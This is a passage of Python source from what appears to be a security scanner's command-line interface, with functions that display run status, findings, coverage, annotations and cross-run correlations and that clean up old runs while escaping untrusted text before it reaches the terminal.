        if v and (k in ("target-kind", "sandbox-floor",
                        "user-agent", "ua-tag")
                  or k.startswith("build-command"))
    ]
    print("Settings: " + (", ".join(setting_parts)
                          if setting_parts else "(defaults)"))

    runs = project.get_run_dirs(sweep=False)
    if runs:
        print(f"\nRuns: {len(runs)}")
        # Column width from the ESCAPED names (what actually prints):
        # escaping can lengthen a hostile name, and a raw-length column
        # would misalign every row after it.
        shown_names = {d: sanitise_for_terminal(d.name, max_len=120)
                       for d in runs}
        name_col = max(max(len(s) for s in shown_names.values()) + 2, 20)
        for d in runs:
            meta = load_run_metadata(d)
            if not isinstance(meta, dict):
                meta = None
            # command/status/output_summary are child-writable run
            # metadata restored verbatim: str()-coerce (a non-string
            # cell would raise TypeError in the :12s format spec and
            # wedge /project status on one junk marker) and escape
            # before the terminal.
            cmd = (sanitise_for_terminal(str(meta.get("command", "?")),
                                         max_len=40)
                   if meta else "?")
            status = (sanitise_for_terminal(str(meta.get("status", "?")),
                                            max_len=32)
                      if meta else "?")
            findings_str = sanitise_for_terminal(
                str(_get_output_summary(d, meta)), max_len=64)
            if status == "completed":
                label = run_status_label(meta)
                status_str = _green(status) if label == status else _yellow(label)
            elif status == "failed":
                status_str = _red(status)
            elif status == "running":
                status_str = _yellow(status)
            else:
                status_str = status
            # Compact provenance tag: "<sha7>[*] repro|llm" (* = modified tree;
            # repro = deterministic/mechanical, llm = LLM-mediated). Empty for
            # legacy/unavailable runs. Appended last so colour codes in
            # status_str don't disturb column padding.
            from core.run.provenance import format_repro_short, format_sha_short
            _manifest = (meta or {}).get("manifest")
            tag = " ".join(
                t for t in (format_sha_short(_manifest), format_repro_short(_manifest)) if t
            )
            line = (f"  {shown_names[d]:<{name_col}s}  {cmd:12s}  "
                    f"{findings_str:24s}  {status_str}")
            print(f"{line}  {tag}" if tag else line)
            # M5 (park is not silence): a run carrying unacknowledged
            # engagement parks surfaces them right here, not only in
            # the run dir. Best-effort — a corrupt marker never wedges
            # /project status; the helper bounds and escapes every
            # marker-derived field.
            try:
                from core.engagement.supervise import parked_run_line
                parked = parked_run_line(d)
            except Exception:
                parked = None
            if parked:
                print(f"    ⚠ {parked}")
        # Graph store summary — best-effort, never breaks status
        import sqlite3 as _graph_sqlite3
        try:
            from core.understand_graph import dashboard_summary, graph_path_for_run
            _gp = graph_path_for_run(Path(project.output_dir))
            if _gp.exists():
                _gs = dashboard_summary(_gp)
                totals = _gs.get("totals") or {}
                if any(totals.values()):
                    print(f"\nGraph store: {_gp.relative_to(Path(project.output_dir))}")
                    parts = []
                    for label, key in (
                        ("entries", "entries"),
                        ("sinks", "sinks"),
                        ("findings", "scan_findings"),
                        ("CodeQL", "codeql_results"),
                        ("hypotheses", "hypotheses"),
                        ("validated", "validated"),
                    ):
                        v = totals.get(key, 0)
                        if v:
                            parts.append(f"{v} {label}")
                    if parts:
                        print(f"  {', '.join(parts)}")
                    cov = _gs.get("validation_coverage", 0.0)
                    if cov > 0:
                        print(f"  Validation coverage: {cov:.0%}")
        except (ImportError, _graph_sqlite3.Error, KeyError, TypeError, ValueError):
            pass

    else:
        print("\nNo runs.")

    _print_disk_usage(project)



def _print_provenance(project) -> None:
    """Print the project-level provenance rollup across all runs."""
    from core.run import load_run_metadata
    from core.run.provenance import aggregate_provenance, format_provenance_rollup

    runs = project.get_run_dirs(sweep=False)
    metadatas = [m if isinstance(m, dict) else None for m in (load_run_metadata(d) for d in runs)]
    print(f"Project: {project.name}")
    print(format_provenance_rollup(aggregate_provenance(metadatas)))


def _print_run_provenance(project, run_query) -> int:
    """Print one run's provenance detail. ``run_query`` matches a run dir by
    exact name, else by unique substring."""
    from core.run import load_run_metadata
    from core.run.metadata import run_status_label
    from core.run.provenance import format_manifest_block

    runs = project.get_run_dirs(sweep=False)
    exact = [d for d in runs if d.name == run_query]
    matches = exact or [d for d in runs if run_query in d.name]
    if not matches:
        print(_problem(f"No run matching '{run_query}' in project '{project.name}'.", "help show"))
        return 1
    if len(matches) > 1:
        print(f"Ambiguous '{run_query}' — matches {len(matches)} runs:")
        for d in matches:
            print(f"  {sanitise_for_terminal(d.name, max_len=120)}")
        return 1

    d = matches[0]
    raw_meta = load_run_metadata(d)
    meta = raw_meta if isinstance(raw_meta, dict) else {}
    print(f"Run: {sanitise_for_terminal(d.name, max_len=120)}")
    # command/status are child-writable run metadata — coerce + escape
    # like the status view's run rows.
    print(f"  Command: "
          f"{sanitise_for_terminal(str(meta.get('command', '?')), max_len=40)}")
    ts = str(meta.get("timestamp") or "")[:19]
    if ts:
        print(f"  When: {sanitise_for_terminal(ts, max_len=32)}")
    print(f"  Status: "
          f"{sanitise_for_terminal(run_status_label(meta), max_len=64)}")
    missing = (meta.get("extra") or {}).get("missing_coverage") if isinstance(meta.get("extra"), dict) else None
    if missing:
        print(f"  Not complete: {sanitise_for_terminal(str(missing), max_len=600)}")
    block = format_manifest_block(meta.get("manifest"))
    print(block or "  (no provenance manifest)")
    return 0


def _print_coverage(project, detailed: bool=False, fail_under=None):
    """Print project coverage — the unified store-backed report (coverage
    state + per-run execution detail), plus the ``--fail-under`` check."""
    from core.coverage.store_summary import (
        coverage_view,
        format_store_threshold_result,
        render_coverage,
        store_coverage_threshold_met,
    )

    base = Path(project.output_dir)
    try:
        run_dirs = list(project.get_run_dirs(sweep=False))
    except Exception as exc:  # noqa: BLE001 — best-effort listing
        import logging as _logging
        _logging.getLogger(__name__).warning("failed to list run dirs: %s", exc)
        run_dirs = []
    # Accessor reads (checklist budget class): flock, project-symlink
    # resolution, and the sharded checklist/ layout in one place.
    from core.inventory import read_checklist
    checklist = read_checklist(base) or None
    if checklist is None:
        for d in run_dirs:
            cl = read_checklist(d)
            if cl:
                checklist = cl
                break
    store_path = base / "coverage.json"
    ann = base / "annotations"

    report = render_coverage(run_dirs, checklist, store_path, ann, detailed=detailed)
    if not report:
        print("No coverage data (no checklist or coverage records found).")
        return False if fail_under is not None else None
    print(report)

    if fail_under is not None:
        view = coverage_view(run_dirs, checklist, store_path, ann)
        if view is None:
            print("\nNo function inventory — coverage threshold N/A.")
            return False
        print()
        print(format_store_threshold_result(view, fail_under))
        return store_coverage_threshold_met(view, fail_under)
    return None


def _print_findings(project, detailed: bool=False) -> None:
    """Print merged findings across all runs.

    Code findings (each run's ``findings.json``) render first; SCA /
    dependency findings (each run's ``sca/findings.json``) render in
    their own section below, so dependency-CVE volume doesn't swamp the
    code-finding table.
    """
    from .findings_utils import merge_sca_findings
    from .merge import merge_findings

    # get_run_dirs returns NEWEST-first; both merge folds take
    # later-overrides-earlier order, so pass oldest-first or the
    # oldest run wins every tie (inverting the latest-wins contract).
    run_dirs = list(reversed(project.get_run_dirs(sweep=False)))
    merged = merge_findings(run_dirs)
    sca_findings = merge_sca_findings(run_dirs)

    if not merged and not sca_findings:
        print("No findings.")
        return

    if merged:
        _print_code_findings(merged, detailed)
    if sca_findings:
        if merged:
            print()
        _print_sca_findings_section(sca_findings, detailed)

    # Re-adjudication signal: the merged view above deliberately lets
    # a recorded disproof outrank a newer claim at the same site —
    # surface the contradiction count so the fold is never SILENT.
    # Counts only here (no finding-derived text reaches the terminal);
    # /project report materialises the full queue artifact.
    # Best-effort: an additive signal must never break the view.
    try:
        from .readjudication import (
            SHAPE_CLAIM_AFTER_DISPROOF,
            SHAPE_INTRA_RUN_SPLIT,
            SHAPE_OVERTURN,
            contradicted_disproof_count,
            detect_project_contradictions,
            queued_count,
            shape_counts,
            suppressed_count,
        )
        readj_records = detect_project_contradictions(run_dirs)
        n_queued = queued_count(readj_records)
        if n_queued:
            n_suppressed = suppressed_count(readj_records)
            # A capped queue must never read as complete.
            capped = (f" +{n_suppressed} further not recorded "
                      f"(record caps)" if n_suppressed else "")
            counts = shape_counts(readj_records)
            parts = []
            if counts.get(SHAPE_CLAIM_AFTER_DISPROOF):
                parts.append(
                    f"{contradicted_disproof_count(readj_records)} "
                    f"recorded disproof(s) contradicted by newer signals")
            if counts.get(SHAPE_OVERTURN):
                parts.append(
                    f"{counts[SHAPE_OVERTURN]} confirmed verdict(s) "
                    f"disproven by a later run")
            if counts.get(SHAPE_INTRA_RUN_SPLIT):
                parts.append(
                    f"{counts[SHAPE_INTRA_RUN_SPLIT]} intra-run "
                    f"final-verdict split(s)")
            if not parts:
                parts.append(f"{n_queued} contradiction signal(s)")
            print()
            print(
                f"⚠️  {'; '.join(parts)} "
                f"({n_queued} queued{capped}) — re-adjudication queue; run "
                f"`/project report` to write the queue artifact. "
                f"Nothing is auto-overturned."
            )
    except Exception:  # noqa: BLE001 — additive trail, never view-fatal
        import logging as _logging
        _logging.getLogger(__name__).debug(
            "re-adjudication detection failed", exc_info=True)


def _print_code_findings(merged, detailed: bool=False) -> None:
    """Render code findings as a grouped table (the original view)."""
    from core.reporting.findings import build_findings_summary, findings_summary_line
    from core.reporting.formatting import (
        get_display_status,
        title_case_type,
        truncate_path,
    )

    from core.security.log_sanitisation import sanitise_for_terminal

    from .findings_utils import count_vulns, group_findings

    vuln_count = count_vulns(merged)
    counts = build_findings_summary(merged)
    groups = group_findings(merged)

    # Summary line
    print(findings_summary_line(counts, vuln_count).replace("**", ""))
    print()

    # Build grouped rows: one row per vuln
    grouped_rows = []  # (file_loc, type, status, cvss, findings_list)
    for findings in groups.values():
        # Use the first finding for display, pick best status/cvss across group
        rep = findings[0]  # representative finding
        fpath = rep.get("file", "")
        fname = fpath.rsplit("/", 1)[-1] if "/" in fpath else fpath

        # Lines: show all lines in the group
        lines_in_group = sorted({f.get("line") or 0 for f in findings})
        if len(lines_in_group) == 1:
            loc = f"{fname}:{lines_in_group[0]}"
        else:
            loc = f"{fname}:{','.join(str(line) for line in lines_in_group)}"
        loc = truncate_path(loc) if loc else "—"

        # file/vuln_type/status are finding-derived (LLM-authored or
        # restored verbatim by /project import) — escape before the
        # aligned table is built so widths match what prints.
        loc = sanitise_for_terminal(loc, max_len=120)
        vtype = sanitise_for_terminal(
            title_case_type(rep.get("vuln_type", "")), max_len=64)
        status = sanitise_for_terminal(get_display_status(rep), max_len=32)

        cvss = rep.get("cvss_score_estimate")
        # Same provenance as the three cells above (nothing upstream
        # coerces it numeric — an import archive restores it verbatim),
        # so it gets the same escape; also keeps len()-based column
        # sizing honest for the aligned table below.
        cvss_str = (sanitise_for_terminal(str(cvss), max_len=16)
                    if cvss is not None else "—")

        grouped_rows.append((loc, vtype, status, cvss_str, findings, fpath))

    grouped_rows.sort(key=lambda r: (r[5], min(f.get("line") or 0 for f in r[4])))

    # Compact table
    headers = ("File", "Type", "Status", "CVSS")
    widths = [len(h) for h in headers]
    for row in grouped_rows:
        for i, cell in enumerate(row[:4]):
            widths[i] = max(widths[i], len(cell))

    fmt = f"  {{:<{widths[0]}s}}  {{:<{widths[1]}s}}  {{:<{widths[2]}s}}  {{:>{widths[3]}s}}"
    print(fmt.format(*headers))
    print(f"  {'-' * widths[0]}  {'-' * widths[1]}  {'-' * widths[2]}  {'-' * widths[3]}")
    for row in grouped_rows:
        print(fmt.format(*row[:4]))

    if not detailed:
        return

    # Detailed view: per-vuln reasoning, proof, PoC
    print()
    pad = len(str(len(grouped_rows)))
    indent = " " * (pad + 5)  # aligns with text after "  [XX] "
    for i, (loc, vtype, status, cvss_str, findings, _) in enumerate(grouped_rows, 1):
        print(f"  [{i:0{pad}d}] {loc} — {vtype} ({status})")

        # Use representative finding for details
        rep = findings[0]

        # Reasoning (stage summaries or analysis)
        reasoning = (
            rep.get("stage_d_summary")
            or rep.get("stage_b_summary")
            or rep.get("candidate_reasoning")
            or rep.get("reasoning")
        )
        if reasoning and isinstance(reasoning, str):
            rlines = reasoning.strip().split("\n")[:2]  # line-model: display slice; lines strip()-normalised and terminal-sanitised
            for ln in rlines:
                print(f"{indent}{sanitise_for_terminal(ln.strip())}")

        # Proof
        proof_source = rep.get("proof_source")
        proof_sink = rep.get("proof_sink")
        if proof_source or proof_sink:
            parts = []
            if proof_source:
                parts.append(
                    f"source: {sanitise_for_terminal(str(proof_source), max_len=200)}")
            if proof_sink:
                parts.append(
                    f"sink: {sanitise_for_terminal(str(proof_sink), max_len=200)}")
            print(f"{indent}Proof: {', '.join(parts)}")

        print()


def _sca_finding_kind(finding):
    """Human label for an SCA finding's class/kind, from its
    ``vuln_type`` tag (``sca:<class>:<kind>``)."""
    vt = finding.get("vuln_type", "")
    tag = vt.removeprefix("sca:")
    return tag.replace("_", " ").replace(":", " · ").title() or "—"


def _sca_finding_package(finding):
    """``ecosystem:name`` for an SCA finding (falls back to the
    ``function`` field, which carries the package name)."""
    sca = finding.get("sca") or {}
    name = sca.get("name") or finding.get("function", "") or "—"
    eco = sca.get("ecosystem", "")
    return f"{eco}:{name}" if eco else name


def _sca_finding_escalations(finding):
    """Cross-detector escalation rationale for an SCA finding, if any.

    Set by SCA's ``supply_chain`` layer when a slopsquat-shaped name
    co-occurs with recent_publish / low_bus_factor / maintainer change;
    explains a bumped severity. Lands at
    ``finding['sca']['evidence']['escalation_reasons']``.
    """
    sca = finding.get("sca") or {}
    evidence = sca.get("evidence") or {}
    reasons = evidence.get("escalation_reasons") or []
    return [str(r) for r in reasons] if isinstance(reasons, list) else []


def _print_sca_findings_section(sca_findings, detailed: bool=False) -> None:
    """Render SCA / dependency findings in their own section.

    Discovered from each run's ``sca/findings.json`` (see
    ``findings_utils.merge_sca_findings``). Sorted by severity so the
    high-signal supply-chain hits (slopsquat / typosquat) surface above
    dependency-CVE volume. Kept separate from the code-finding table
    because these are dep-level (no source file:line).
    """
    def _sev_rank(finding):
        # Shared ascending ranking, negated for the worst-first table;
        # none/info/unlabelled tie at the bottom (the SCA producer's
        # equality) and break on the package-name key below.
        return -severity_rank(finding.get("severity") or "")

    ordered = sorted(sca_findings, key=lambda f: (_sev_rank(f), _sca_finding_package(f)))

    print(f"Supply chain / dependencies (SCA) — {len(ordered)} findings")
    print()

    rows = []
    for f in ordered:
        sev = (f.get("severity") or "").strip()
        # Package/kind/severity cells derive from the scanned tree's
        # manifests and external OSV data (and survive /project import
        # verbatim) — escape at construction so the column widths are
        # computed from the escaped strings, like _print_status does.
        rows.append((
            sanitise_for_terminal(str(_sca_finding_package(f)), max_len=120),
            sanitise_for_terminal(str(_sca_finding_kind(f)), max_len=120),
            sanitise_for_terminal(sev.title(), max_len=40) if sev else "—",
        ))

    headers = ("Package", "Kind", "Severity")
    widths = [len(h) for h in headers]
    for r in rows:
        for i, cell in enumerate(r):
            widths[i] = max(widths[i], len(cell))
    fmt = f"  {{:<{widths[0]}s}}  {{:<{widths[1]}s}}  {{:<{widths[2]}s}}"
    print(fmt.format(*headers))
    print(f"  {'-' * widths[0]}  {'-' * widths[1]}  {'-' * widths[2]}")
    for r in rows:
        print(fmt.format(*r))

    if not detailed:
        return

    print()
    pad = len(str(len(ordered)))
    indent = " " * (pad + 5)

    for i, f in enumerate(ordered, 1):
        # Advisory titles/descriptions come from external OSV/registry
        # data (and survive /project import verbatim) — escape.
        title = sanitise_for_terminal(
            str(f.get("title") or _sca_finding_package(f)), max_len=200)
        print(f"  [{i:0{pad}d}] {title}")
        desc = f.get("description")
        if desc and isinstance(desc, str):
            for ln in desc.strip().split("\n")[:2]:  # line-model: display slice; lines strip()-normalised and terminal-sanitised
                print(f"{indent}{sanitise_for_terminal(ln.strip())}")
        for reason in _sca_finding_escalations(f):
            print(f"{indent}escalated: {sanitise_for_terminal(str(reason))}")
        print()


def _finding_label(f) -> str:
    """Location-based label for a finding (terminal-safe: file and
    function names are target-derived)."""
    from .findings_utils import finding_file
    return sanitise_for_terminal(
        f"{finding_file(f) or '?'}:{f.get('function', '?')}:{f.get('line', '?')}",
        max_len=200,
    )


def _parse_since(spec: str):
    """Parse a ``--since`` value (``7d`` / ``24h`` etc.) into a
    cutoff timestamp. Returns None on bad input."""
    import time
    if not spec:
        return None
    spec = spec.strip().lower()
    if not spec:
        return None
    multipliers = {"s": 1, "m": 60, "h": 3600, "d": 86400, "w": 604800}
    if spec[-1] in multipliers:
        try:
            n = float(spec[:-1])
        except ValueError:
            return None
        if n < 0:
            return None
        return time.time() - n * multipliers[spec[-1]]
    try:
        n = float(spec)
        if n < 0:
            return None
        return time.time() - n
    except ValueError:
        return None


def _print_annotations(
    project, status_filter=None, source_filter=None, file_filter=None,
    cwe_filter=None, rule_id_filter=None, grep=None, since=None,
) -> int:
    """List annotations across all runs in the project.

    Walks every run dir's ``annotations/`` subdir plus the project's
    own top-level ``annotations/`` dir (operator-driven manual notes
    land there when the active project has no specific run scope).
    Deduplicates on (file, function), keeping the most recent annotation
    per pair (last-writer-wins by run mtime).
    """
    from core.annotations import iter_all_annotations

    from .findings_utils import safe_run_mtime

    cutoff = _parse_since(since) if since is not None else None
    if since is not None and cutoff is None:
        print(f"raptor: bad --since value {since!r}; expected "
              f"e.g. ``7d`` / ``24h`` / ``30m``")
        return 1

    # Candidate annotation roots: one per run dir + the project root.
    roots = []
    for rd in project.get_run_dirs(sweep=False):
        ann_dir = rd / "annotations"
        if ann_dir.exists():
            # safe_run_mtime: the run dir can vanish between the
            # exists() probe and the stat (concurrent /project clean,
            # manual rm) — a vanished dir sorts oldest instead of
            # crashing the listing.
            roots.append((safe_run_mtime(rd), ann_dir))
    project_ann = Path(project.output_dir) / "annotations"
    if project_ann.exists():
        # Project-level annotations win over run-level (operator
        # notes are higher-priority than LLM emissions).
        roots.append((float("inf"), project_ann))
    if not roots:
        print("No annotations.")
        return 0

    # Sort by mtime (oldest first) so later writes overwrite earlier
    # in the dedup map.
    roots.sort(key=lambda r: r[0])
    # Track origin root per (file, function) so the --since filter
    # can stat the right annotation .md file post-dedup.
    by_pair = {}  # (file, function) → (Annotation, root)
    for _mtime, root in roots:
        for ann in iter_all_annotations(root):
            by_pair[(ann.file, ann.function)] = (ann, root)

    pairs = list(by_pair.values())
    if status_filter:
        pairs = [(a, r) for (a, r) in pairs
                 if a.metadata.get("status") == status_filter]
    if source_filter:
        pairs = [(a, r) for (a, r) in pairs
                 if a.metadata.get("source") == source_filter]
    if file_filter:
        pairs = [(a, r) for (a, r) in pairs if a.file == file_filter]
    if cwe_filter:
        pairs = [(a, r) for (a, r) in pairs
                 if a.metadata.get("cwe") == cwe_filter]
    if rule_id_filter:
        pairs = [(a, r) for (a, r) in pairs
                 if rule_id_filter in (a.metadata.get("rule_id") or "")]
    if grep:
        needle = grep.lower()
        def _matches(a):
            if needle in a.body.lower():
                return True
            return any(
                needle in str(v).lower() for v in a.metadata.values()
            )
        pairs = [(a, r) for (a, r) in pairs if _matches(a)]
    if cutoff is not None:
        from core.annotations import annotation_path
        kept = []
        for a, r in pairs:
            try:
                mtime = annotation_path(r, a.file).stat().st_mtime
            except OSError:
                continue
            if mtime >= cutoff:
                kept.append((a, r))
        pairs = kept

    anns = [a for a, _r in pairs]
    anns.sort(key=lambda a: (a.file, a.function))
    if not anns:
        print("No annotations match the filter.")
        return 0

    print(f"{len(anns)} annotation(s):")
    # File/function/status/source come from annotation .md files that
    # agents (and /project import) write — a hand-crafted file bypasses
    # the storage writer's validation, so every column is escaped at
    # construction and the widths are computed from the escaped
    # strings (the _print_status discipline).
    rows = []
    for a in anns:
        status = str(a.metadata.get("status", "-"))
        source = str(a.metadata.get("source", "-"))
        # Annotation bodies are free prose (agent-written ones are
        # hint-tier, untrusted) — escape the excerpt.
        snippet = sanitise_for_terminal(" ".join(a.body.split())[:60], max_len=80)
        rows.append((
            sanitise_for_terminal(a.file, max_len=200),
            sanitise_for_terminal(a.function, max_len=120),
            sanitise_for_terminal(status, max_len=40),
            sanitise_for_terminal(source, max_len=40),
            snippet,
        ))
    file_w = max(len(r[0]) for r in rows)
    fn_w = max(len(r[1]) for r in rows)
    for file_c, fn_c, status, source, snippet in rows:
        print(f"  {file_c:<{file_w}}  {fn_c:<{fn_w}}  "
              f"{status:<14}  {source:<5}  {snippet}")
    return 0


def _print_diff(result) -> None:
    """Print diff results."""
    if result["new"]:
        print(f"New ({len(result['new'])}):")
        for f in result["new"]:
            print(_green(f"  + {_finding_label(f)}"))
    if result["removed"]:
        print(f"Removed ({len(result['removed'])}):")
        for f in result["removed"]:
            print(_red(f"  - {_finding_label(f)}"))
    if result["changed"]:
        print(f"Changed ({len(result['changed'])}):")
        for c in result["changed"]:
            # label and both statuses are finding-derived (diff.py
            # builds them raw for the JSON payload) — escape at the
            # print site like the new/removed rows' _finding_label.
            label = sanitise_for_terminal(str(c["label"]), max_len=200)
            before = sanitise_for_terminal(
                str(c.get("status_before", "?")), max_len=60)
            after = sanitise_for_terminal(
                str(c.get("status_after", "?")), max_len=60)
            print(_yellow(f"  ~ {label} ({before} → {after})"))
    print(f"Unchanged: {result['unchanged']}")


def _print_correlate_counts(counts: dict) -> None:
    """One-line correlation header. Integer statistics only — every
    value is int()-coerced so nothing foreign can render here."""
    parts = [f"Runs: {int(counts.get('runs') or 0)}",
             f"Findings: {int(counts.get('total_unique_findings') or 0)}"]
    if counts.get("disagreements"):
        parts.append(f"Disagreements: {int(counts['disagreements'])}")
    if counts.get("new_findings"):
        parts.append(f"New: {int(counts['new_findings'])}")
    if counts.get("potentially_resolved"):
        parts.append(f"Resolved?: {int(counts['potentially_resolved'])}")
    if counts.get("token_enforcement_drift"):
        parts.append(
            f"Token drift: {int(counts['token_enforcement_drift'])}",
        )
    print(f"  {' | '.join(parts)}")


def _do_correlate(project, json_out: bool=False) -> None:
    """Cross-run finding correlation — action-oriented output."""

    from .correlate import correlate_project

    from core.security.log_sanitisation import sanitise_for_terminal

    result = correlate_project(project)

    if json_out:
        # ensure_ascii like _emit_json_payload (C1 controls pass raw
        # through bare JSON); insertion order kept — this lane never
        # sorted its keys.
        print(json.dumps(result, indent=2, ensure_ascii=True, default=str))
        return

    print(f"Project: {project.name}")
    _print_correlate_counts(result["summary"])

    # --- Actions (primary output) ---
    actions = result["actions"]
    if actions:
        _SIGILS = {
            "disagreement": "[!]",
            "new_finding": "[+]",
            "resolved": "[~]",
            "tool_gap": "[>]",
        }
        print(f"\n  Actions ({len(actions)})")
        print(f"  {'─' * 60}")
        for a in actions[:10]:
            sigil = _SIGILS.get(a["category"], "[?]")
            label = sanitise_for_terminal(
                a["category"].upper().replace("_", " "), max_len=32)
            # Action summaries embed finding-derived text (files,
            # vuln types) — escape every foreign field.
            print(f"  {sigil} {label}  "
                  f"{sanitise_for_terminal(str(a['summary']), max_len=200)}")
            detail = a.get("detail", {})
            if a["category"] == "disagreement":
                for v in detail.get("verdicts", []):
                    m = (f" ({sanitise_for_terminal(str(v['model']), max_len=64)})"
                         if v.get("model") else "")
                    print(f"      {sanitise_for_terminal(str(v['run']), max_len=64)}: "
                          f"{sanitise_for_terminal(str(v['status']), max_len=32)}{m}")
            elif a["category"] == "resolved":
                absent = detail.get("absent_from", [])
                if absent:
                    print("      absent from: "
                          f"{sanitise_for_terminal(', '.join(absent), max_len=200)}")
        if len(actions) > 10:
            print(f"  ... and {len(actions) - 10} more (use --json for full list)")
    else:
        print("\n  No actions — findings are consistent across runs.")

    # --- Suggested next runs ---
    suggested = result.get("tool_gaps", {}).get("suggested_next_runs", [])
    if suggested:
        print("\n  Next steps:")
        for cmd in suggested:
            print(f"    → {sanitise_for_terminal(str(cmd), max_len=200)}")

    # --- Token-enforcement drift (compact, hint-tier) ---
    token_drift = result.get("token_enforcement_drift") or []
    if token_drift:
        print(f"\n  Token-enforcement drift ({len(token_drift)}):")
        for rec in token_drift[:10]:
            print(
                "    "
                f"{sanitise_for_terminal(str(rec.get('file', '?')), max_len=120)}: "
                f"{sanitise_for_terminal(str(rec.get('prior_status', '?')), max_len=32)}"
                " -> "
                f"{sanitise_for_terminal(str(rec.get('current_status', '?')), max_len=32)}"
                f" [{sanitise_for_terminal(str(rec.get('change', '?')), max_len=32)}]"
                f" ({sanitise_for_terminal(str(rec.get('prior_run', '?')), max_len=64)}"
                " -> "
                f"{sanitise_for_terminal(str(rec.get('current_run', '?')), max_len=64)})",
            )
        if len(token_drift) > 10:
            print(f"    ... and {len(token_drift) - 10} more (use --json)")
        print("    Hint-tier: a lost_enforcement row is re-review food for "
              "token-guard disproofs, never an auto-overturn.")

    # --- Persistent findings (compact) ---
    persistent = result["persistent_findings"]
    if persistent:
        display = persistent[:10]
        rows = []
        for pf in display:
            models = ", ".join(pf.get("models") or []) or "—"
            rows.append((
                sanitise_for_terminal(
                    f"{pf['file']}:{pf['line']}" if pf.get("file") else "?",
                    max_len=120),
                sanitise_for_terminal(str(pf.get("vuln_type", "")), max_len=64),
                sanitise_for_terminal(str(pf.get("status", "")), max_len=32),
                f"{pf['runs_seen']} runs",
                sanitise_for_terminal(models, max_len=120),
            ))
        headers = ("Location", "Type", "Status", "Seen", "Models")
        widths = [len(h) for h in headers]
        for row in rows:
            for i, cell in enumerate(row):
                widths[i] = max(widths[i], len(cell))
        fmt = (f"  {{:<{widths[0]}s}}  {{:<{widths[1]}s}}  {{:<{widths[2]}s}}"
               f"  {{:>{widths[3]}s}}  {{:<{widths[4]}s}}")
        print(f"\n  Persistent ({len(persistent)}):")
        print(fmt.format(*headers))
        print(f"  {'-' * widths[0]}  {'-' * widths[1]}  {'-' * widths[2]}  {'-' * widths[3]}  {'-' * widths[4]}")
        for row in rows:
            print(fmt.format(*row))
        if len(persistent) > 10:
            print(f"  ... and {len(persistent) - 10} more")

    # --- Tool coverage (one line) ---
    tool_cov = result["tool_coverage"]
    if tool_cov:
        cov_parts = [f"{tool}: {len(files)}" for tool, files in tool_cov.items()]
        print(f"\n  Coverage: {', '.join(cov_parts)} files")


def _print_interrupted_clean(plan):
    for name in plan.get('deleted', []):
        print(f"  Deleted before stopping: {sanitise_for_terminal(name)}")
    for name in plan.get('partially_removed', []):
        print(f"  Partially removed: {sanitise_for_terminal(name)}")
    if plan.get('deleted') or plan.get('partially_removed'):
        print('Cleanup stopped. Inspect the remaining directories before retrying.')


def _do_clean(project, keep, dry_run, yes, dedup: bool=False) -> int:
    """Clean old runs from a project. With ``dedup``, the deletion set is the
    coverage-aware lossless subset (runs fully subsumed by a survivor) rather
    than recency-based ``--keep N``."""
    from .clean import (
        execute_clean,
        execute_sources_sweep,
        eligible_clean_dirs,
        plan_clean,
        plan_dedup,
        plan_sources_sweep,
    )

    plan = plan_dedup(project) if dedup else plan_clean(project, keep=keep)

    for name in plan.get("skipped_live", []):
        print(f"  Skipped (still running): {name}")

    # Extraction-cache sweep rides every clean: _sources entries whose
    # archive sha no surviving run (nor the project's own archive
    # target) references are reclaimed alongside the runs. Bounded and
    # age-gated — see plan_sources_sweep. Best-effort: a sweep-plan
    # hiccup must never block the run clean.
    try:
        sources_plan = plan_sources_sweep(project, plan["delete_dirs"])
    except Exception as exc:  # noqa: BLE001
        import logging as _logging
        _logging.getLogger(__name__).warning(
            "sources sweep planning failed: %s", exc)
        sources_plan = {"delete_dirs": [], "deleted": [], "freed_bytes": 0}

    if not plan["deleted"] and not sources_plan["deleted"]:
        print("No redundant runs to dedup." if dedup else "Nothing to clean.")
        return 0

    # Per-type breakdown
    for cmd_type, info in plan["by_type"].items():
        if info["delete"] == 0:
            continue
        freed = info["freed_bytes"] / 1024 / 1024
        print(f"  {cmd_type}: {info['total']} → {info['keep']} ({freed:.1f}MB to free)")

    freed_mb = plan['freed_bytes'] / 1024 / 1024
    total_runs = len(plan['deleted']) + len(plan['kept'])
    print(f"\n  Total: {total_runs} runs → {len(plan['kept'])} runs ({freed_mb:.1f}MB to free)")

    if sources_plan["deleted"]:
        src_mb = sources_plan["freed_bytes"] / 1024 / 1024
        print(f"  _sources cache: {len(sources_plan['deleted'])} "
              f"unreferenced extraction(s) to sweep ({src_mb:.1f}MB)")
        for name in sources_plan["deleted"]:
            print(f"    {sanitise_for_terminal(name, max_len=120)}")

    if plan.get('size_incomplete') or sources_plan.get('size_incomplete'):
        print('  Size estimate is incomplete: some paths could not be inspected.')

    # Coverage-aware: classify what each removal costs (read-only).
    consequences = _classify_clean_coverage(project, plan)
    if consequences:
        from core.coverage.clean import format_consequence
        print()
        for c in consequences:
            print(format_consequence(c))
        lost = [c for c in consequences if c.lossy]
        if lost:
            n = sum(len(c.findings_lost) for c in lost)
            print(_red(f"  ⚠ {n} unique finding(s) across {len(lost)} run(s) "
                       f"will become re-review gaps (found-then-lost)."))

    if dry_run:
        print("\n(dry run — no changes)")
        return 0

    if not yes and not _confirm("\nProceed? [y/N] "):
        print("Cancelled.")
        return 1

    # Revalidate retention/dedup policy after the unbounded confirm wait.
    # Eligibility can only shrink the confirmed set, never add a new victim.
    allowed = eligible_clean_dirs(project, keep=keep, dedup=dedup)
    reported_live = set(plan.get("skipped_live", []))

    def snapshot(victim):
        selected = {"delete_dirs": [victim]}
        current = _classify_clean_coverage(project, selected)
        _apply_clean_coverage(project, selected, current)

    try:
        execute_clean(plan, output_path=project.output_path,
                      eligible_dirs=allowed, before_delete=snapshot)
    except BaseException:
        try:
            _print_interrupted_clean(plan)
        except BaseException:
            pass  # Progress reporting must never replace the cleanup error.
        raise
    freed_mb = plan["freed_bytes"] / 1024 / 1024
    for name in plan.get("skipped_live", []):
        if name not in reported_live:
            print(f"  Skipped (still running): {sanitise_for_terminal(name)}")
    for key, reason in (("skipped_retained", "retention rechecked"),
                        ("skipped_changed", "directory changed since plan")):
        for name in plan.get(key, []):
            print(f"  Skipped ({reason}): {sanitise_for_terminal(name)}")
    for name in plan["deleted"]:
        print(_red(f"  Deleted: {name}"))
    if sources_plan["deleted"]:
        # The sweep executor re-vets the plan at the last moment: the
        # confirm wait above is unbounded and a cache HIT doesn't bump
        # an entry's mtime, so a run that started while we waited can
        # have re-referenced a planned entry. The refresh only ever
        # SHRINKS the confirmed set; a re-plan failure deletes
        # nothing. Same containment root as the run clean.
